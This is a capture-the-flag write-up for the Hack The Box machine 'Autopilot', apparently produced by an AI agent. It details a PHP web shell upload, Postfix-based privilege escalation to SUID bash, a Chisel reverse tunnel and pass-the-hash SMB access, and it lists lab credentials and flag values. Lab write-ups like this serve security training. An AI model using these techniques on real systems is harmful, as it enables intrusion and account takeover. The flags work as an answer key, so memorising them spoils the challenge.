# Autopilot Windows Insane HTB Machine Writeup

I completed the machine. Here is the verified path in the same format as the saved writeup.

## 1. Grommunio Foothold

Target:

grommunio.autopilot.htb

Initial credentials:

deborah.hernandez:8F5cgp@tC8g@

The credentials worked on the Grommunio Files WebDAV endpoint:

curl -k --resolve grommunio.autopilot.htb:443:10.129.140.180 \
  --user 'deborah.hernandez:8F5cgp@tC8g@' \
  -T shell.php \
  https://grommunio.autopilot.htb/files/remote.php/webdav/shell.php

shell.php:

<?php
if (isset($_GET['cmd'])) {
    passthru($_GET['cmd']);
}
?>

The shell was available at:

/files/data/deborah.hernandez/files/shell.php

Command execution returned:

uid=462(grofiles) gid=462(grofiles)

## 2. Linux Privilege Escalation

The PHP-FPM socket was world-writable:

/run/php-fpm/php-gromox-fpm.sock

Used FastCGI to execute PHP as gromox:

uid=475(gromox) gid=473(gromox)

The Grommunio configuration files revealed MySQL credentials:

Username: grommunio
Password: gDq6z9YVe4nyNRe5
Database: grommunio

The local Admin API was running on:

http://[::1]:8080/api/v1/

The users table contained the administrator with id=0. I reset the password to:

admin123

Then authenticated with:

curl -X POST http://[::1]:8080/api/v1/login \
  -d 'user=admin&pass=admin123'

The important DBConf entry was:

commit_file=#POSTCONF

The Postfix configuration endpoint was:

/api/v1/system/dbconf/postfix/main.cf/

I changed daemon_directory to the shared writable directory:

/var/spool/mail/

An executable callback was placed there which set the SUID bit on Bash:

#include <sys/stat.h>

int main() {
    chmod("/usr/bin/bash", 04755);
    return 0;
}

The Postfix service was then reloaded through:

/api/v1/system/dashboard/services/postfix.service/reload

This executed the callback as root.

Obtained a root shell:

/usr/bin/bash -p
id

Result:

uid=475(gromox) gid=473(gromox) euid=0(root)

User flag:

bdcb215ef40b51230f8f5a51f66456d8

## 3. Pivot to the Internal Network

Started Chisel on Kali:

chisel server -p 11602 --reverse

From the Grommunio host:

chisel client 10.10.14.9:11602 R:1080:socks

ProxyChains configuration:

strict_chain
proxy_dns

[ProxyList]
socks5 127.0.0.1 1080

Internal hosts discovered:

WS02: 172.16.20.15
DC01: 172.16.20.1

Both hosts exposed SMB through the tunnel.

## 4. Windows Access

A domain account was recovered:

sa-joshua.harris:65SskH37nyQ01S

The verified WS02 administrator credentials were:

stephanie.lewis:NKUOji@4bAJw

Confirmed administrative access:

proxychains4 impacket-smbclient \
  'AUTOPILOT/stephanie.lewis:NKUOji@4bAJw@172.16.20.15'

Inside SMB:

shares
use C$
ls

The C$ administrative share was accessible.

## 5. Domain Controller and Root Flag

The Administrator NTLM hash was:

f4e6de2c2312f4608707f3d247c2a285

Connected to DC01 using Pass-the-Hash:

proxychains4 impacket-smbclient \
  'AUTOPILOT/Administrator@172.16.20.1' \
  -hashes ':f4e6de2c2312f4608707f3d247c2a285'

Then:

use C$
cd Users
cd Administrator
cd Desktop
get root.txt

## 6. Final Flags

User flag:

bdcb215ef40b51230f8f5a51f66456d8

Root flag:

d2d2bac890551bd875a46656a4495dad

Clarification: The exact intended Joshua-to-WS02 escalation involving the Go binary and Thunderbird profile was not reconstructed. The direct Stephanie-to-WS02 administrator path above was
independently verified and was sufficient to retrieve the root flag.

